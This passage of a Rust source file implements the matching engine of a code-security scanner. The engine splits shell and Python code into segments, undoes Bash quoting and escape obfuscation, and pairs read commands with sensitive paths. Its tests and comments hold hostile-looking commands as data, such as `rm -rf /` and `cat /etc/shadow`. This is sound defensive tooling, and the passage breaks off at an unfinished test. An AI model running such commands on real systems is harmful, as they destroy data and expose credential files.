//! Regex matching that turns rules and code into findings.
//!
//! Originally ported from V1's `regex_engine.py`, with two matching modes:
//! a plain rule reports every match of its pattern, while a rule carrying
//! `target_regexes` matches at the level of command segments and additionally
//! requires a target hit positioned after the main hit within the same segment.
//!
//! For [`Language::Bash`], V2 intentionally extends V1 by normalizing POSIX
//! lexical obfuscation (`\<newline>`, inline backslash escapes, and adjacent
//! literal quote concatenation) as a monotonic fallback view; V1 follow-up
//! alignment is tracked separately.

use std::collections::HashSet;
use std::sync::OnceLock;

use fancy_regex::{Assertion, Expr, Regex as FancyRegex, RegexBuilder as FancyRegexBuilder};

use crate::errors::CodeScanError;
use crate::findings::Finding;
use crate::rules::{Language, RuleDefinition};

mod prefilter;

/// Minimum work budget for a single shipped-rule match.
///
/// Python's V1 `re` engine has no equivalent 1-million-step ceiling. This floor
/// keeps moderately large, benign snippets from becoming false engine errors.
const MIN_BACKTRACK_LIMIT: usize = 8_000_000;
/// Backtracking work allowed per input byte before the absolute safety cap.
const BACKTRACK_STEPS_PER_BYTE: usize = 128;
/// Hard bound for an RPC frame, including a 4 MiB maximum request body.
const MAX_BACKTRACK_LIMIT: usize = 32_000_000;

/// Command separators used to split code into segments: `;`, newline, `|`, `&&`.
///
/// Mirrors V1's `re.compile(r"[;\n|]|&&")`. `|` is a literal inside the class,
/// and `&&` is a separate alternative tried after the single-character class.
fn segment_separator() -> &'static FancyRegex {
    static SEPARATOR: OnceLock<FancyRegex> = OnceLock::new();
    SEPARATOR.get_or_init(|| {
        // The pattern is a fixed, valid literal, so compilation cannot fail.
        FancyRegex::new(r"[;\n|]|&&").expect("segment separator is a valid regex")
    })
}

/// Collapses newlines inside parentheses into spaces.
///
/// Python allows implicit line continuation inside `()`, so a multi-line call
/// like `open(\n '/etc/shadow'\n)` must read as one logical line for
/// segment-level matching to see the call and its arguments together. Depth is
/// updated before the newline test, exactly as V1 does.
fn normalize_python_parens(code: &str) -> String {
    let mut result = String::with_capacity(code.len());
    let mut depth: usize = 0;
    for ch in code.chars() {
        match ch {
            '(' => depth += 1,
            ')' => depth = depth.saturating_sub(1),
            _ => {}
        }
        if ch == '\n' && depth > 0 {
            result.push(' ');
        } else {
            result.push(ch);
        }
    }
    result
}

fn is_shell_special_or_whitespace(ch: char) -> bool {
    ch.is_whitespace()
        || matches!(
            ch,
            ';' | '|'
                | '&'
                | '<'
                | '>'
                | '('
                | ')'
                | '$'
                | '`'
                | '\\'
                | '\''
                | '"'
                | '*'
                | '?'
                | '['
                | ']'
                | '#'
                | '~'
        )
}

fn ansi_c_quote_body_start(chars: &[char], dollar_idx: usize) -> Option<usize> {
    let mut j = dollar_idx + 1;
    while j < chars.len() {
        if chars[j] == '\\' && j + 1 < chars.len() && chars[j + 1] == '\n' {
            j += 2;
        } else if chars[j] == '\\'
            && j + 2 < chars.len()
            && chars[j + 1] == '\r'
            && chars[j + 2] == '\n'
        {
            j += 3;
        } else {
            break;
        }
    }
    (j < chars.len() && chars[j] == '\'').then_some(j + 1)
}

/// Decodes the body of a bash `$'...'` string, or `None` when it uses an escape
/// this normalizer does not model (`\cX`, malformed numeric escapes).
fn decode_ansi_c_body(body: &[char]) -> Option<String> {
    let mut out = String::new();
    let mut i = 0;
    while i < body.len() {
        let c = body[i];
        i += 1;
        if c != '\\' {
            out.push(c);
            continue;
        }
        let esc = *body.get(i)?;
        i += 1;
        let digits = |start: usize, max: usize, radix: u32| {
            let mut end = start;
            while end < body.len() && end - start < max && body[end].is_digit(radix) {
                end += 1;
            }
            (end > start).then(|| {
                let text: String = body[start..end].iter().collect();
                (u32::from_str_radix(&text, radix).ok(), end)
            })
        };
        match esc {
            'a' => out.push('\u{07}'),
            'b' => out.push('\u{08}'),
            'e' | 'E' => out.push('\u{1b}'),
            'f' => out.push('\u{0c}'),
            'n' => out.push('\n'),
            'r' => out.push('\r'),
            't' => out.push('\t'),
            'v' => out.push('\u{0b}'),
            '\\' | '\'' | '"' | '?' => out.push(esc),
            '0'..='7' => {
                let (value, end) = digits(i - 1, 3, 8)?;
                out.push(char::from_u32(value? & 0xff)?);
                i = end;
            }
            'x' | 'u' | 'U' => {
                let max = match esc {
                    'x' => 2,
                    'u' => 4,
                    _ => 8,
                };
                let (value, end) = digits(i, max, 16)?;
                out.push(char::from_u32(value?)?);
                i = end;
            }
            _ => return None,
        }
    }
    Some(out)
}

fn consume_ansi_c_quoted(chars: &[char], body_start: usize, out: &mut String) -> usize {
    let mut i = body_start;
    let mut body = Vec::new();
    let mut closed = false;
    while i < chars.len() {
        let c = chars[i];
        i += 1;
        if c == '\\' && i < chars.len() {
            body.push(c);
            body.push(chars[i]);
            i += 1;
        } else if c == '\'' {
            closed = true;
            break;
        } else {
            body.push(c);
        }
    }
    // Only a fully decoded, metacharacter-free word can safely collapse to its
    // plain spelling (`$'\x63at'` -> `cat`); anything else keeps the raw form.
    if closed
        && let Some(decoded) = decode_ansi_c_body(&body)
        && !decoded
            .chars()
            .any(|ch| is_shell_special_or_whitespace(ch) || ch.is_control())
    {
        out.push_str(&decoded);
        return i;
    }
    out.push('$');
    out.push('\'');
    out.extend(body);
    if closed {
        out.push('\'');
    }
    i
}

fn consume_quoted_literal(chars: &[char], start: usize, quote: char, out: &mut String) -> usize {
    let mut buf = String::new();
    let mut j = start + 1;
    let mut closed = false;
    while j < chars.len() {
        let c = chars[j];
        if c == quote {
            closed = true;
            j += 1;
            break;
        }
        if quote == '"' && c == '\\' && j + 1 < chars.len() {
            let next = chars[j + 1];
            if next == '\n' {
                j += 2;
                continue;
            }
            if next == '\r' && j + 2 < chars.len() && chars[j + 2] == '\n' {
                j += 3;
                continue;
            }
            buf.push(c);
            buf.push(next);
            j += 2;
            continue;
        }
        buf.push(c);
        j += 1;
    }
    if closed && !buf.chars().any(is_shell_special_or_whitespace) {
        out.push_str(&buf);
    } else {
        out.push(quote);
        out.push_str(&buf);
        if closed {
            out.push(quote);
        }
    }
    j
}

/// Normalizes POSIX Bash lexical obfuscation that leaves execution semantics
/// intact:
/// - `\<newline>` (`\n` or `\r\n`) line continuations outside single quotes
/// - Inline backslash escapes before plain non-metacharacters (`c\u\r\l` -> `curl`)
/// - Adjacent/empty single or double quotes around plain token fragments
///   (`c'u'r'l` -> `curl`, `r""m` -> `rm`) while preserving quotes that enclose
///   whitespace, expansions, or shell metacharacters.
fn normalize_bash_lexical(code: &str) -> String {
    let mut out = String::with_capacity(code.len());
    let chars: Vec<char> = code.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];
        let at_comment_start =
            i == 0 || chars[i - 1].is_whitespace() || matches!(chars[i - 1], ';' | '|' | '&' | '(');
        if ch == '#' && at_comment_start {
            while i < chars.len() && chars[i] != '\n' {
                out.push(chars[i]);
                i += 1;
            }
            if i < chars.len() {
                out.push('\n');
                i += 1;
            }
            continue;
        }

        if ch == '$'
            && let Some(body_start) = ansi_c_quote_body_start(&chars, i)
        {
            i = consume_ansi_c_quoted(&chars, body_start, &mut out);
            continue;
        }

        if ch == '\\' {
            if i + 1 < chars.len() {
                let next = chars[i + 1];
                if next == '\n' {
                    i += 2;
                    continue;
                }
                if next == '\r' && i + 2 < chars.len() && chars[i + 2] == '\n' {
                    i += 3;
                    continue;
                }
                if is_shell_special_or_whitespace(next) {
                    out.push('\\');
                }
                out.push(next);
                i += 2;
                continue;
            }
            out.push('\\');
            i += 1;
            continue;
        }

        if ch == '\'' || ch == '"' {
            i = consume_quoted_literal(&chars, i, ch, &mut out);
            continue;
        }

        out.push(ch);
        i += 1;
    }

    out
}

fn bash_word_break(byte: u8) -> bool {
    matches!(byte, b' ' | b'\t' | b'&' | b'(' | b')' | b'<' | b'>')
}

fn bash_boundary(byte: Option<u8>) -> bool {
    match byte {
        None => true,
        Some(byte) => bash_word_break(byte) || matches!(byte, b';' | b'\n' | b'|'),
    }
}

fn bash_case_word(bytes: &[u8], start: usize) -> bool {
    bytes[start..].starts_with(b"case") && bash_boundary(bytes.get(start + 4).copied())
}

fn bash_command_prefix_len(bytes: &[u8], start: usize) -> usize {
    const WORDS: [&[u8]; 10] = [
        b"if", b"then", b"else", b"elif", b"do", b"while", b"until", b"time", b"coproc", b"select",
    ];
    let symbol = bytes.get(start).copied();
    if matches!(symbol, Some(b'{' | b'!')) && bash_boundary(bytes.get(start + 1).copied()) {
        return 1;
    }
    WORDS
        .iter()
        .find_map(|word| {
            (bytes[start..].starts_with(word)
                && bash_boundary(bytes.get(start + word.len()).copied()))
            .then_some(word.len())
        })
        .unwrap_or(0)
}

fn bash_identifier_end(bytes: &[u8], start: usize) -> Option<usize> {
    let first = *bytes.get(start)?;
    if !(first.is_ascii_alphabetic() || first == b'_') {
        return None;
    }
    let mut i = start + 1;
    while let Some(&byte) = bytes.get(i) {
        if byte.is_ascii_alphanumeric() || byte == b'_' {
            i += 1;
        } else {
            break;
        }
    }
    Some(i)
}

fn bash_empty_parens_end(bytes: &[u8], start: usize) -> Option<usize> {
    let mut i = start;
    while matches!(bytes.get(i).copied(), Some(b' ' | b'\t')) {
        i += 1;
    }
    (bytes.get(i) == Some(&b'(') && bytes.get(i + 1) == Some(&b')')).then_some(i + 2)
}

fn bash_function_header_len(bytes: &[u8], start: usize) -> usize {
    if bytes[start..].starts_with(b"function") && bash_boundary(bytes.get(start + 8).copied()) {
        let mut i = start + 8;
        while matches!(bytes.get(i).copied(), Some(b' ' | b'\t' | b'\n' | b'\r')) {
            i += 1;
        }
        let Some(end) = bash_identifier_end(bytes, i) else {
            return 0;
        };
        return bash_empty_parens_end(bytes, end).unwrap_or(end) - start;
    }
    let Some(end) = bash_identifier_end(bytes, start) else {
        return 0;
    };
    bash_empty_parens_end(bytes, end).map_or(0, |end| end - start)
}

fn bash_command_header_len(bytes: &[u8], start: usize) -> usize {
    let prefix = bash_command_prefix_len(bytes, start);
    if prefix > 0 {
        prefix
    } else {
        bash_function_header_len(bytes, start)
    }
}

fn bash_paren_advance(byte: u8, word_start: &mut bool, command_start: &mut bool) {
    *word_start = bash_word_break(byte) || matches!(byte, b';' | b'\n' | b'|');
    if matches!(byte, b';' | b'\n' | b'|' | b'&') {
        *command_start = true;
    } else if !matches!(byte, b' ' | b'\t' | b'<' | b'>') {
        *command_start = false;
    }
}

enum BashQuoteFrame {
    Quote {
        delimiter: u8,
        escapes: bool,
    },
    Parens {
        word_start: bool,
        command_start: bool,
    },
}

fn bash_quote_end(bytes: &[u8], start: usize, ansi_c: bool) -> Option<usize> {
    let quote = bytes[start];
    let mut frames = vec![BashQuoteFrame::Quote {
        delimiter: quote,
        escapes: ansi_c || quote == b'"',
    }];
    let mut i = start + 1;
    while let Some(&byte) = bytes.get(i) {
        let next = bytes.get(i + 1).copied();
        match frames.last_mut()? {
            BashQuoteFrame::Quote { delimiter, escapes } => match byte {
                byte if byte == *delimiter => {
                    frames.pop();
                    if frames.is_empty() {
                        return Some(i + 1);
                    }
                }
                b'\\' if *escapes && next.is_some() => i += 1,
                b'$' if *delimiter == b'"' && next == Some(b'(') => {
                    // Quotes inside a substitution belong to its own lexical context.
                    frames.push(BashQuoteFrame::Parens {
                        word_start: true,
                        command_start: true,
                    });
                    i += 1;
                }
                b'`' if *delimiter == b'"' => frames.push(BashQuoteFrame::Quote {
                    delimiter: b'`',
                    escapes: true,
                }),
                _ => {}
            },
            BashQuoteFrame::Parens {
                word_start,
                command_start,
            } => match byte {
                b'\'' | b'"' | b'`' => {
                    *word_start = false;
                    *command_start = false;
                    frames.push(BashQuoteFrame::Quote {
                        delimiter: byte,
                        escapes: byte != b'\'',
                    });
                }
                b'$' if next == Some(b'\'') => {
                    *word_start = false;
                    *command_start = false;
                    frames.push(BashQuoteFrame::Quote {
                        delimiter: b'\'',
                        escapes: true,
                    });
                    i += 1;
                }
                b'$' if next == Some(b'(') => {
                    *word_start = false;
                    *command_start = false;
                    frames.push(BashQuoteFrame::Parens {
                        word_start: true,
                        command_start: true,
                    });
                    i += 1;
                }
                b'(' => {
                    *word_start = true;
                    *command_start = false;
                    frames.push(BashQuoteFrame::Parens {
                        word_start: true,
                        command_start: true,
                    });
                }
                b')' => {
                    frames.pop();
                }
                b'\\' if next.is_some() => {
                    if next != Some(b'\n') {
                        *word_start = false;
                        *command_start = false;
                    }
                    i += 1;
                }
                b'#' if *word_start => {
                    i = bytes[i..].iter().position(|&b| b == b'\n')? + i;
                    continue;
                }
                // Case patterns close with `)`, so use legacy boundaries instead of guessing.
                b'c' if *word_start && *command_start && bash_case_word(bytes, i) => return None,
                byte if *word_start && *command_start && bash_command_header_len(bytes, i) > 0 => {
                    i += bash_command_header_len(bytes, i) - 1;
                }
                byte => bash_paren_advance(byte, word_start, command_start),
            },
        }
        i += 1;
    }
    None
}

fn split_bash_segments(code: &str) -> Option<Vec<String>> {
    let bytes = code.as_bytes();
    let mut segments = Vec::new();
    let mut start = 0;
    let mut i = 0;
    let mut word_start = true;
    while i < bytes.len() {
        let width = match bytes[i] {
            b'\'' | b'"' => {
                i = bash_quote_end(bytes, i, false)?;
                word_start = false;
                continue;
            }
            b'$' if bytes.get(i + 1) == Some(&b'\'') => {
                i = bash_quote_end(bytes, i + 1, true)?;
                word_start = false;
                continue;
            }
            b'\\' if i + 1 < bytes.len() => {
                // Only an immediately following LF is a raw Bash continuation.
                if bytes[i + 1] != b'\n' {
                    word_start = false;
                }
                i += 2;
                continue;
            }
            b'#' if word_start => {
                while i < bytes.len() && bytes[i] != b'\n' {
                    i += 1;
                }
                continue;
            }
            b';' | b'\n' | b'|' => 1,
            b'&' if bytes.get(i + 1) == Some(&b'&') => 2,
            byte => {
                word_start = bash_word_break(byte);
                i += 1;
                continue;
            }
        };
        // Only ASCII separators create slice boundaries, even after skipping escaped UTF-8 bytes.
        segments.push(code[start..i].to_owned());
        i += width;
        start = i;
        word_start = true;
    }
    segments.push(code[start..].to_owned());
    Some(segments)
}

fn segments_for_language(code: &str, language: Language) -> Result<Vec<String>, CodeScanError> {
    match language {
        Language::Python => split_segments(&normalize_python_parens(code)),
        Language::Bash => match split_bash_segments(code) {
            Some(segments) => Ok(segments),
            // Incomplete shell text keeps the legacy separators.
            None => split_segments(code),
        },
    }
}

/// Splits `code` on command separators, reproducing Python's `re.split`.
///
/// The separator has no capture groups, so separators are dropped and empty
/// segments between adjacent separators are preserved, matching V1.
///
/// # Errors
/// Returns [`CodeScanError::EngineResource`] if the backtracking matcher
/// exhausts its budget, which cannot happen for this fixed literal pattern but
/// is propagated rather than unwrapped.
fn split_segments(code: &str) -> Result<Vec<String>, CodeScanError> {
    let separator = segment_separator();
    let mut segments = Vec::new();
    let mut last = 0;
    for found in separator.find_iter(code) {
        let matched = found.map_err(|_| CodeScanError::EngineResource)?;
        segments.push(code[last..matched.start()].to_owned());
        last = matched.end();
    }
    segments.push(code[last..].to_owned());
    Ok(segments)
}

/// A compiled rule pattern: linear-time `regex` when the AST is regular,
/// otherwise the backtracking `fancy-regex` VM.
enum CompiledRegex {
    Linear(regex::Regex),
    Fancy(FancyRegex),
}

impl CompiledRegex {
    fn find_iter_text(&self, code: &str) -> Result<Vec<String>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern
                .find_iter(code)
                .map(|found| found.as_str().to_owned())
                .collect()),
            Self::Fancy(pattern) => {
                let mut out = Vec::new();
                for found in pattern.find_iter(code) {
                    let text = found.map_err(|_| CodeScanError::EngineResource)?;
                    out.push(text.as_str().to_owned());
                }
                Ok(out)
            }
        }
    }

    fn first_match_start(&self, code: &str) -> Result<Option<usize>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.find(code).map(|found| found.start())),
            Self::Fancy(pattern) => Ok(pattern
                .find(code)
                .map_err(|_| CodeScanError::EngineResource)?
                .map(|found| found.start())),
        }
    }

    fn is_match_from(&self, code: &str, start: usize) -> Result<bool, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.is_match_at(code, start)),
            Self::Fancy(pattern) => Ok(pattern
                .find_from_pos(code, start)
                .map_err(|_| CodeScanError::EngineResource)?
                .is_some()),
        }
    }
}

/// Lowers a parsed pattern to `regex` crate syntax when it uses only regular
/// constructs; returns `None` for lookarounds, backreferences, conditionals,
/// atomic groups, subroutine calls, and fancy-only word boundaries (`\<`, `\>`).
/// Returns `true` when `pattern` contains an inline flag group that disables
/// Unicode mode (for example `(?-u)`, `(?i-u:...)`, or `(?-iu:...)`).
fn disables_unicode_mode(pattern: &str) -> bool {
    let bytes = pattern.as_bytes();
    let mut i = 0;
    while i + 2 < bytes.len() {
        if bytes[i] == b'\\' {
            i += 2;
            continue;
        }
        if bytes[i] == b'(' && bytes[i + 1] == b'?' {
            let mut j = i + 2;
            while j < bytes.len() && bytes[j].is_ascii_alphabetic() {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'-' {
                j += 1;
                let mut disables_u = false;
                while j < bytes.len() && bytes[j].is_ascii_alphabetic() {
                    if bytes[j] == b'u' {
                        disables_u = true;
                    }
                    j += 1;
                }
                if disables_u && j < bytes.len() && matches!(bytes[j], b':' | b')') {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn lower_to_regex(pattern: &str) -> Option<String> {
    // Unicode mode affects class and word-boundary semantics in ways the AST
    // does not carry; keep such patterns on the original matcher.
    if disables_unicode_mode(pattern) {
        return None;
    }
    let tree = Expr::parse_tree(pattern).ok()?;
    let mut out = String::with_capacity(pattern.len());
    emit_regex_syntax(&tree.expr, &mut out, 0).then_some(out)
}

fn emit_regex_syntax(expr: &Expr, buf: &mut String, precedence: u8) -> bool {
    match expr {
        Expr::Empty => true,
        Expr::Any { newline } => {
            buf.push_str(if *newline { "(?s:.)" } else { "." });
            true
        }
        Expr::Assertion(assertion) => emit_assertion(*assertion, buf),
        Expr::Literal { val, casei } => emit_literal(val, *casei, buf),
        Expr::Concat(children) => emit_concat(children, buf, precedence),
        Expr::Alt(children) => emit_alt(children, buf, precedence),
        Expr::Group(child) => {
            buf.push('(');
            if !emit_regex_syntax(child, buf, 0) {
                return false;
            }
            buf.push(')');
            true
        }
        Expr::Repeat {
            child,
            lo,
            hi,
            greedy,
        } => emit_repeat(child, (*lo, *hi, *greedy), buf, precedence),
        Expr::Delegate { inner, casei, .. } => emit_delegate(inner, *casei, buf),
        _ => false,
    }
}

fn emit_assertion(assertion: Assertion, buf: &mut String) -> bool {
    let syntax = match assertion {
        Assertion::StartText => r"\A",
        Assertion::EndText => r"\z",
        Assertion::StartLine { crlf: false } => "(?m:^)",
        Assertion::EndLine { crlf: false } => "(?m:$)",
        Assertion::StartLine { crlf: true } => "(?Rm:^)",
        Assertion::EndLine { crlf: true } => "(?Rm:$)",
        Assertion::WordBoundary => r"\b",
        Assertion::NotWordBoundary => r"\B",
        Assertion::LeftWordBoundary | Assertion::RightWordBoundary => return false,
    };
    buf.push_str(syntax);
    true
}

fn emit_literal(val: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    if val.is_empty() {
        buf.push_str("(?:)");
    } else {
        buf.push_str(&regex::escape(val));
    }
    if casei {
        buf.push(')');
    }
    true
}

fn emit_concat(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 1 {
        buf.push_str("(?:");
    }
    for child in children {
        if !emit_regex_syntax(child, buf, 2) {
            return false;
        }
    }
    if precedence > 1 {
        buf.push(')');
    }
    true
}

fn emit_alt(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 0 {
        buf.push_str("(?:");
    }
    for (index, child) in children.iter().enumerate() {
        if index != 0 {
            buf.push('|');
        }
        if !emit_regex_syntax(child, buf, 1) {
            return false;
        }
    }
    if precedence > 0 {
        buf.push(')');
    }
    true
}

fn emit_repeat(
    child: &Expr,
    bounds: (usize, usize, bool),
    buf: &mut String,
    precedence: u8,
) -> bool {
    let (lo, hi, greedy) = bounds;
    if precedence > 2 {
        buf.push_str("(?:");
    }
    if !emit_regex_syntax(child, buf, 3) {
        return false;
    }
    match (lo, hi) {
        (0, 1) => buf.push('?'),
        (0, usize::MAX) => buf.push('*'),
        (1, usize::MAX) => buf.push('+'),
        (lo, hi) => {
            buf.push('{');
            buf.push_str(&lo.to_string());
            if lo != hi {
                buf.push(',');
                if hi != usize::MAX {
                    buf.push_str(&hi.to_string());
                }
            }
            buf.push('}');
        }
    }
    if !greedy {
        buf.push('?');
    }
    if precedence > 2 {
        buf.push(')');
    }
    true
}

fn emit_delegate(inner: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    buf.push_str(inner);
    if casei {
        buf.push(')');
    }
    true
}

/// Compiles a rule pattern, attributing failure to the rule.
///
/// Patterns that only use regular constructs (including word boundaries) run
/// on the linear-time `regex` engine; fancy-only constructs keep the
/// backtracking VM and its input-scaled budget.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] naming the rule when the engine
/// rejects the pattern.
fn compile(pattern: &str, rule_id: &str, input_len: usize) -> Result<CompiledRegex, CodeScanError> {
    if let Some(linear) =
        lower_to_regex(pattern).and_then(|lowered| regex::Regex::new(&lowered).ok())
    {
        return Ok(CompiledRegex::Linear(linear));
    }
    let mut builder = FancyRegexBuilder::new(pattern);
    builder.backtrack_limit(backtrack_limit(input_len));
    builder
        .build()
        .map(CompiledRegex::Fancy)
        .map_err(|_| CodeScanError::RegexCompile(rule_id.to_owned()))
}

/// Work budget for one backtracking match over `input_len` bytes.
///
/// Shared with the inline interpreter extractor, whose pattern also runs on the
/// backtracking VM and is similarly bounded by the 4 MiB request limit.
pub(crate) fn backtrack_limit(input_len: usize) -> usize {
    input_len
        .saturating_mul(BACKTRACK_STEPS_PER_BYTE)
        .clamp(MIN_BACKTRACK_LIMIT, MAX_BACKTRACK_LIMIT)
}

/// Collapse redundant POSIX path separators (`//` and `/./`) in `text` while
/// preserving URL scheme separators (`://` and `file:///`) so target patterns
/// still match obfuscated paths such as `/etc//shadow` or `/etc/./shadow`.
fn normalize_redundant_path_separators(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut collapsed = String::with_capacity(text.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'/' {
            let start = i;
            while i < bytes.len() && bytes[i] == b'/' {
                i += 1;
            }
            let run_len = i - start;
            if collapsed.ends_with(':') && run_len >= 2 {
                if run_len >= 3 {
                    collapsed.push_str("///");
                } else {
                    collapsed.push_str("//");
                }
            } else {
                collapsed.push('/');
            }
        } else {
            let ch = text[i..].chars().next().unwrap();
            collapsed.push(ch);
            i += ch.len_utf8();
        }
    }
    while collapsed.contains("/./") {
        collapsed = collapsed.replace("/./", "/");
    }
    collapsed
}

/// Segment-level matching for a rule that declares `target_regexes`.
///
/// Splits the code into segments, then keeps a segment when the main pattern
/// matches it and at least one target pattern also matches at a position
/// strictly after the main match. The stripped segment is the evidence, exactly
/// as V1 records it.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for an unusable pattern, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
fn match_with_targets(
    code: &str,
    main: &CompiledRegex,
    target_patterns: &[CompiledRegex],
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    let segments = segments_for_language(code, language)?;

    let mut evidence = Vec::new();
    for segment in &segments {
        let Some(main_start) = main.first_match_start(segment)? else {
            continue;
        };
        let Some(first_char) = segment[main_start..].chars().next() else {
            continue;
        };
        let search_from = main_start + first_char.len_utf8();
        let mut satisfied = false;
        for target in target_patterns {
            if target.is_match_from(segment, search_from)? {
                satisfied = true;
                break;
            }
        }
        if !satisfied {
            let tail = &segment[search_from..];
            if tail.contains("//") || tail.contains("/./") {
                let normalized_tail = normalize_redundant_path_separators(tail);
                if normalized_tail != tail {
                    let mut normalized_segment =
                        String::with_capacity(search_from + normalized_tail.len());
                    normalized_segment.push_str(&segment[..search_from]);
                    normalized_segment.push_str(&normalized_tail);
                    for target in target_patterns {
                        if target.is_match_from(&normalized_segment, search_from)? {
                            satisfied = true;
                            break;
                        }
                    }
                }
            }
        }
        if satisfied {
            evidence.push(segment.trim().to_owned());
        }
    }
    Ok(evidence)
}

/// Runs every rule against `code` and returns one finding per matching rule.
///
/// Rules are evaluated in the order given, and a matching rule contributes
/// exactly one finding whose evidence holds all of its matches.
///
/// A rule whose `target_regexes` is present but empty is treated as a plain
/// rule: V1 gates the segment path on Python truthiness, where an empty list is
/// false, so an empty list must not switch on segment matching here either.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for a pattern the engine rejects, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
pub fn run_regex_rules(
    code: &str,
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    run_regex_rules_for_inputs(&[code], rules, language)
}

pub(crate) fn run_regex_rules_for_inputs(
    inputs: &[&str],
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    let normalized_inputs: Vec<Option<String>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Bash
                && (code.contains('\\') || code.contains('\'') || code.contains('"'))
            {
                let norm = normalize_bash_lexical(code);
                (norm != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let input_len = inputs
        .iter()
        .map(|code| code.len())
        .chain(
            normalized_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(String::len)),
        )
        .max()
        .unwrap_or(0);
    let mut findings = Vec::new();
    for rule in rules {
        let pattern = compile(&rule.regex, &rule.rule_id, input_len)?;
        let targets = rule
            .target_regexes
            .iter()
            .flatten()
            .map(|target| compile(target, &rule.rule_id, input_len))
            .collect::<Result<Vec<_>, _>>()?;
        // At 250,000 bytes the scaled budget reaches its absolute ceiling.
        // input_len is the maximum input length, including for batched scans.
        // Above that, a plain rule's work keeps growing with the input while the
        // allowance stops, so Python patterns can exhaust it just as Bash ones
        // did. The linear candidate search keeps any language's large plain
        // rules within budget; segment and target rules stay on the original
        // matcher because their work is already bounded per segment.
        let large_plain_rule =
            targets.is_empty() && input_len >= MAX_BACKTRACK_LIMIT / BACKTRACK_STEPS_PER_BYTE;
        let prefilter = if large_plain_rule {
            prefilter::Prefilter::new(&rule.regex)
        } else {
            None
        };
        let mut evidence = Vec::new();
        // Match independently: joining calls could manufacture a shell pipeline.
        for (idx, code) in inputs.iter().enumerate() {
            let mut matched =
                match_single_input(code, &pattern, &targets, prefilter.as_ref(), language)?;
            if let Some(norm) = normalized_inputs[idx].as_deref() {
                let normalized =
                    match_single_input(norm, &pattern, &targets, prefilter.as_ref(), language)?;
                let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                let additions: Vec<_> = normalized
                    .iter()
                    .filter(|ev| seen.insert(ev.as_str()))
                    .cloned()
                    .collect();
                matched.extend(additions);
            }
            evidence.extend(matched);
        }
        if evidence.is_empty() {
            continue;
        }
        findings.push(Finding {
            rule_id: rule.rule_id.clone(),
            severity: rule.severity,
            desc_zh: rule.desc_zh.clone(),
            desc_en: rule.desc_en.clone(),
            evidence,
        });
    }
    Ok(findings)
}

fn match_single_input(
    code: &str,
    pattern: &CompiledRegex,
    targets: &[CompiledRegex],
    prefilter: Option<&prefilter::Prefilter>,
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    if targets.is_empty() {
        if let Some(matches) = prefilter.and_then(|matcher| matcher.find_all(code)) {
            return Ok(matches);
        }
        return pattern.find_iter_text(code);
    }
    match_with_targets(code, pattern, targets, language)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Severity;

    fn plain_rule(rule_id: &str, regex: &str, severity: Severity) -> RuleDefinition {
        RuleDefinition {
            rule_id: rule_id.to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: regex.to_owned(),
            severity,
            target_regexes: None,
        }
    }

    #[test]
    fn plain_rule_reports_every_match_as_evidence() {
        let rules = [plain_rule("digits", r"\d+", Severity::Warn)];
        let findings = run_regex_rules("a1 b22 c333", &rules, Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["1", "22", "333"]);
    }

    #[test]
    fn rule_with_no_match_produces_no_finding() {
        let rules = [plain_rule("never", r"zzz", Severity::Warn)];
        assert!(
            run_regex_rules("abc", &rules, Language::Bash)
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn empty_target_list_falls_back_to_plain_matching() {
        // Python treats `if []` as false, so an empty target list must scan the
        // whole input with the main pattern rather than by segment.
        let mut rule = plain_rule("empty-targets", r"rm", Severity::Deny);
        rule.target_regexes = Some(Vec::new());
        let findings = run_regex_rules("rm -rf /", &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["rm"]);
    }

    #[test]
    fn target_rule_requires_a_target_after_the_main_match_in_one_segment() {
        // Real target rules pair a read command with a sensitive path, as in
        // shell-read-sensitive-file. Only the segment where the path follows the
        // command is evidence; `;` splits the surrounding commands away.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "ls -la ; cat /etc/shadow ; echo done";
        let findings = run_regex_rules(code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["cat /etc/shadow"]);
    }

    #[test]
    fn target_before_main_in_segment_does_not_match() {
        // The sensitive path precedes the command in the same segment, so V1's
        // `target.start > main.start` gate rejects it.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules("/etc/shadow cat", &[rule], Language::Bash).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
